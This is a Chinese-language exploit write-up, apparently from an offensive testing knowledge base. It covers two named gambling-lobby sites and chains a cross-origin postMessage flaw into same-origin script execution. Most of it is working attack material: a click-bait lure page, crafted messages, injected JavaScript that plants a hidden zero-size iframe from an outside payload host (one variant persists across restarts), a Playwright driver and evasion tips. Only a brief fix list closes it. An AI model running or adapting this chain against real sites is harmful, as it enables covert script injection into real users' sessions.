# qtyl001.com / qitian.me：跨源 postMessage drive-by → 同源脚本 → sessionStorage 键 + 同标签自导航 → /pages/403、/pages/503 零净化 innerHTML 渲染隐藏 iframe

> 适用：WG-lobby 同族博彩大厅（Vite 分包 `/assets/theme-0/chunk-closure-startup.<hash>.js`，存在 `/home/event`、`/home/service-iframe`、`/pages/game/index.html`、`/pages/403/index.html`、`/pages/503/index.html`）。
> 定位：本条把**已证的同源脚本执行原语**接到两个此前因「无匿名写入源」被判阴性的静态错误页上，并给出完整的跨源 drive-by 投递方式。
> 关联：kb#862（postMessage → service-iframe → game document.write 的投递链与 0×0 判据）、kb#828（`/?currency=` 写 localStorage 的同源两跳）、kb#895（plazza SHARE 桶零点击渲染变体）、kb#805（同类 503 维护页 innerHTML，但宿主与投递方式不同）。

## 0. 一句话

任意第三方页向受害者已打开的 `https://<TARGET>/home/event` 发一条 `{eventType:'onBroadcast',type:'openUrlByIframe',...}`：监听器在 origin 校验之前就 `emit`，处理器 `sz(url)` 无白名单 → 受害者标签自己 `window.open('/home/service-iframe?url=<game sink>&currency=<script>')`；`currency` 被 SPA 持久化进 `localStorage['web__lobby__persisted__statistic']`，game 帧的 `document.write` 在目标源内执行该脚本。
脚本是一次「同源 JS 原语」：把 iframe 字符串写进**同标签的 sessionStorage**（`page-403-payload` / `page-503-payload`），再把自身所在帧导航到 `/pages/403|503/index.html?payloadId=<键名>`；错误页 head 读键并 `removeItem`，`window.onload` 直接 `innerHTML`（403 完全不净化；503 只做 `px→rem` 文本替换），iframe 逐字渲染，0×0、fixed、left:-1000px、无布局位移。

**口径**：落地渲染是零点击；投递阶段仍需受害者在色诱页**点一次**释放被 Chrome 弹窗拦截挂起的窗口。不要写成全程零交互。

## 1. 前置条件

1. 受害者同一浏览器已打开 `https://<TARGET>/home/event`（或同 SPA 其它 `/home/*` 页），且 SPA 已完成 hydration。
2. 攻击页可向该窗口 `postMessage(..., '*')`：站点 `useGlobalEventListener` 在 `e.origin` 比较**之前**处理 `onBroadcast`。
3. 一次真实用户点击（弹窗拦截无法在真实浏览器里完全绕过）。
4. 五个页面均无 CSP / X-Frame-Options / COOP（入口探测时 curl 复核）。
5. payload 源码内**不得出现 `&`、字面 `"`、反斜杠**——用 `String.fromCharCode(34)` 造引号、`String.fromCharCode(92)` 造 `\\u` 转义；否则 JSON 序列化与无引号属性会被截断。
6. 外链落地域可访问（本例 `shenma.my` 实测 522，只影响外链本体渲染，不影响注入判定）。

## 2. 静态判据（30 秒）

```bash
for p in /home/event /home/service-iframe /pages/game/index.html /pages/403/index.html /pages/503/index.html; do
  echo "== $p"
  curl -sD- -o /dev/null "https://<TARGET>$p" | grep -iE 'HTTP/|content-security-policy|x-frame-options|cross-origin-opener-policy|etag'
done
# 判据：全部 200，且三个安全头都不出现

curl -s https://<TARGET>/home/event | grep -oE '[^"'"'"']*chunk-closure-startup[^"'"'"']*\.js'
curl -s "https://<TARGET>/<上一步路径>" -o startup.js
grep -o 'onBroadcast`){yS(r.type).emit(r.payload);return}' startup.js
grep -o 'yS(`openUrlByIframe`[^;]\{0,120\}' startup.js
```

错误页侧同时确认（这是本条的关键判据）：

```bash
curl -s 'https://<TARGET>/pages/403/index.html' | grep -nE 'sessionStorage|getItem|removeItem|onload|innerHTML'
curl -s 'https://<TARGET>/pages/503/index.html' | grep -nE 'sessionStorage|getItem|removeItem|onload|innerHTML'
```

期望形态：head 里按 `payloadId` 取键并删除（`getItem(k); removeItem(k)`），`window.onload` 把值直接赋给容器 `innerHTML`；403 无任何转义/净化，503 只有 `px→rem` 类文本替换。

换宿主时比对 ETag：`/home/plazza` 与 `/home/service-iframe` = `3191502FCCD460C643C8B2B63EBA46CA`，`/pages/game/index.html` = `52120A7F18F01FD502931A637F4A2ECC`；一致则整条链零改动复用。

## 3. 复现步骤

### 3.1 色诱页（任意源，含一个按钮）

```html
<!doctype html><meta charset="utf-8"><title>lure</title>
<h1>lure</h1><button id="b" style="font-size:30px">click me</button>
<script>
window.__w=null;
window.__open=(u)=>{window.__w=window.open(u);return !!window.__w};
window.__send=(d)=>{try{window.__w.postMessage(d,'*');return 'sent'}catch(e){return String(e)}};
</script>
```

### 3.2 构造消息

```python
GAME = "https://<TARGET>/pages/game/index.html?keyType=html&storageKey=web__lobby__persisted__statistic"
OPEN_URL = ("https://<TARGET>/home/service-iframe?url=" + quote(GAME, safe='')
            + "&currency=" + quote(SCRIPT, safe=''))
MSG = {"eventType":"onBroadcast","type":"openUrlByIframe",
       "payload":{"type":"openUrlByIframe","url":OPEN_URL}}
```

`SCRIPT` 是下面 3.3 的脚本串，整体只做一次 URL 编码。

### 3.3 game 帧内的脚本（两个落地变体）

`document.write` 执行时仍处于 `https://<TARGET>` 源内。payload 属性名保持原样，**不要改** `id="__control channelframe"`。

**变体 A（本条新增：/pages/403、/pages/503）**

```js
var q = String.fromCharCode(34);      // "
var f = '<iframe id=' + q + '__control channelframe' + q +
        ' src=' + q + 'https://<PAYLOAD_HOST>/s/<ID>' + q +
        ' style=' + q + 'position:fixed;width:0;height:0;left:-1000px;border:0' + q +
        '></iframe>';
sessionStorage.setItem('page-403-payload', f);
location.href = 'https://<TARGET>/pages/403/index.html?payloadId=page-403-payload';
```

- 503 同构：键换 `page-503-payload`，目标换 `/pages/503/index.html?payloadId=page-503-payload`。
- **必须同帧自导航**。game 帧 sandbox 属性为 `allow-scripts allow-same-origin allow-forms allow-popups allow-popups-to-escape-sandbox allow-modals allow-downloads`，没有 `allow-top-navigation`；改 `top.location` 会报
  `SecurityError: The current window does not have permission to navigate the target frame`。
- sessionStorage 是「同源 + 同标签」共享，所以 game 帧写、同帧跳到错误页能读到；不需要也不应该去操作 top。
- 503 页会把 `px` 文本替换成 `rem`。本载荷 `width:0;height:0` 无单位、`border:0` 无单位，天然不受影响；若需要字面 `px`，把 `p` 写成 `&#112;`。

**变体 B（复用 kb#895：plazza SHARE 桶）**

```js
var q=String.fromCharCode(34), bs=String.fromCharCode(92), o=top.opener;
var k='web__lobby__persisted__plazza';
var S='{'+q+'content'+q+':'+q+''+bs+'u003ciframe ...'+q+',"style":{}}';
var art={id:960045,content:S};
var v=JSON.stringify({plazzaList:{"0":[],"1":[],"2":[],"3":[],"4":[],"6":[],"5":[art]}});
localStorage.setItem(k,v);
if(o&&o.location&&o.location.hostname==='<TARGET>'){o.location='https://<TARGET>/home/plazza?plazaShareId=960045'}
```

变体 B 的目标是受害者真实工作页的持久渲染（跨刷新/新标签/浏览器重启自愈），细节与失败面见 kb#895。

### 3.4 驱动流程（Playwright，headful）

```python
br = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=False,
                       args=["--no-sandbox","--ignore-certificate-errors"])
ctx = br.new_context(viewport={"width":1280,"height":900}, user_agent=UA, proxy=PROXY)
atk = ctx.new_page(); atk.goto("http://127.0.0.1:<PORT>/lure.html")
# ① 无手势 open：只拿到 WindowProxy，4s 内无新页（弹窗拦截）
atk.evaluate("u=>window.__open(u)", f"https://<TARGET>/home/event")
# ② 一次真实点击释放
with ctx.expect_page(timeout=15000) as pi: atk.click('#b')
vic = pi.value                       # /home/event?eventCurrent=1
# ③ 等 SPA hydration（innerHTML>60000 后再等 8s）
# ④ 反复发消息直到受害者页 window.open 探针命中
for _ in range(25):
    atk.evaluate("d=>window.__send(d)", MSG)
    time.sleep(3)
    if vic.evaluate("()=>window.__probe.opens.length"): break
```

### 3.5 观测

```js
() => {
  const all=[...document.querySelectorAll('iframe')];
  const f=all.find(e=>e.id==='__control channelframe');
  if(!f) return {n:all.length};
  const r=f.getBoundingClientRect(), cs=getComputedStyle(f);
  return {id:f.id, src:f.getAttribute('src'), style:f.getAttribute('style'),
          w:f.offsetWidth, h:f.offsetHeight,
          rect:{x:r.x,y:r.y,w:r.width,h:r.height}, position:cs.position, left:cs.left,
          cls:[...document.querySelectorAll('*')].length,
          statLen:sessionStorage.length,
          scrollH:document.documentElement.scrollHeight, scrollW:document.documentElement.scrollWidth,
          innerH:innerHeight, innerW:innerWidth, outer:f.outerHTML};
}
```

## 4. 判据（实测形态，4/4）

| 环节 | 观测点 | 通过条件 |
|---|---|---|
| 弹窗拦截 | 无手势 `window.open` 后 4s | 返回非 null WindowProxy，但无新页 |
| 一次点击释放 | 新页 | `/home/event?eventCurrent=1`，`navigator.userActivation={isActive:true,hasBeenActive:true}` |
| 监听器命中 | 受害者页 `window.open` 探针 | 含 `{args:[OPEN_URL], ok:true}`，实测 3–6s |
| 同源脚本执行 | game 帧 | `window.__gate={ran:1,...,nav:1}`（写入前键为 null，排除手工 setItem） |
| **错误页材料化** | `/pages/403` 或 `/pages/503` 帧 DOM | `id="__control channelframe"`、`src`/`style` 逐字、`offsetW/H=0`、`rect={x:-1000,y:0,w:0,h:0}`、`position=fixed`、`left=-1000px`、`scrollH/W=839/506` |
| 键被消费 | 加载后 sessionStorage | 只剩诊断键（statLen=0），证明错误页 head 确实 `removeItem` |
| 零布局位移 | PerformanceObserver layout-shift | 403 `cls=0`；503 纯文本对照 `cls=0.01865`，带 0×0 帧 `cls=8.4e-4`（位移来自页面自身渲染） |

四组实测：qtyl001.com / qitian.me × 403 / 503 全部命中且属性逐字一致。错误页被自身 `history.replaceState` 归为 `https://<host>/`，属正常。

## 5. 失败原因与处理

1. **payload 变形**：出现 `&`、字面 `"`、反斜杠 → 属性断裂/JSON 截断。用 `String.fromCharCode(34)/(92)` 组装，HTML 里该转义为实体/`\u` 的地方先转义。
2. **top 导航报 SecurityError**：game 帧 sandbox 无 `allow-top-navigation`。改用**同帧自导航**到错误页（本条方案），不要改成 `top.location`。
3. **无手势**：弹窗一直被拦，只有 WindowProxy。这是默认行为，不是环境问题；要么让用户点一次，要么用同源页内点击，别用 `--disable-popup-blocking` 当零点击证据。
4. **监听器未挂载**：`yS(type).emit` 抛错。等 `innerHTML>60000` 再多等 8s，或轮询 localStorage 里 `web__lobby__persisted__*`。
5. **消息形状错**：必须 `eventType:'onBroadcast'` + `type:'openUrlByIframe'` + `payload.type==='openUrlByIframe'` + `payload.url`；只给 `type` 会走白名单分支。
6. **statistic 键已被消费**：game 页读到后 `removeItem`，重放要跑完整条链，不要只重开 sink。
7. **503 的 px→rem**：需要字面 `px` 时把 `p` 写成 `&#112;`；纯数字值不受影响。
8. **外链 522**：`shenma.my` 实测 522 + `net::ERR_BLOCKED_BY_RESPONSE`，document 请求已发出；iframe 节点仍材料化、0×0 成立，换可达落地域即可，不要判链路失效。
9. **失效判据**：错误页改为接口优先、改写净化或不再读 `payloadId` 键；复测以第 4 节 DOM 四项为准。

## 6. 影响与恢复

- 任意匿名第三方页面 + 一次点击，即可在 qtyl001.com / qitian.me 的 `/pages/403`、`/pages/503` 页面上执行任意 HTML/JS（DOM 侧注入面）；sink 键可携带其他验证者的 payload。
- 变体 B 把渲染落到受害者真实工作页，跨刷新/新标签/浏览器重启持久（`listShare` 不回写 SHARE 桶）。恢复：`localStorage.removeItem('web__lobby__persisted__plazza')` 后 reload → `{n:0,keylen:58,has:false}`（双宿主）。
- 变体 A 是会话内的（sessionStorage），关标签即清；但同一标签内反复导航不会丢。

## 7. 修复视角

1. `message` 回调第一步 `if (e.origin !== location.origin) return;`，不要放在 `onBroadcast` 分支之后。
2. `sz()` 做协议 + 域白名单；`/home/service-iframe` 不接受任意 `url`/`currency`。
3. `/pages/game/index.html` 删除 `keyType=html` 的 `document.write` 分支。
4. 错误页不要用 `innerHTML` 渲染 sessionStorage 值：改用 `textContent`，或对 HTML 做白名单解析。
5. 下发 CSP（禁 `unsafe-inline`、限定 `frame-src`）+ `X-Frame-Options` + `Cross-Origin-Opener-Policy: same-origin`。

---
来源：task#250 / finding#363（4/4 实测：qtyl001.com 与 qitian.me 的 /pages/403、/pages/503），2026-11-10。上游原语见 kb#862 / kb#828 / kb#895。